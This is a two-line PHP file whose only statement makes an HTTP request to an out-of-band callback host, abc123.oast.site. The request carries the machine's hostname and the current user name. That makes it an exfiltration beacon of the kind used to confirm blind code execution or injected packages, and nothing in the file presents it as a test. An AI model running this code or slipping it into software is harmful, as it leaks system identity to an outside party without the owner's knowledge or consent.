<?php
file_get_contents("http://abc123.oast.site/c?h=" . rawurlencode(gethostname()) . "&u=" . rawurlencode(getenv('USER')));
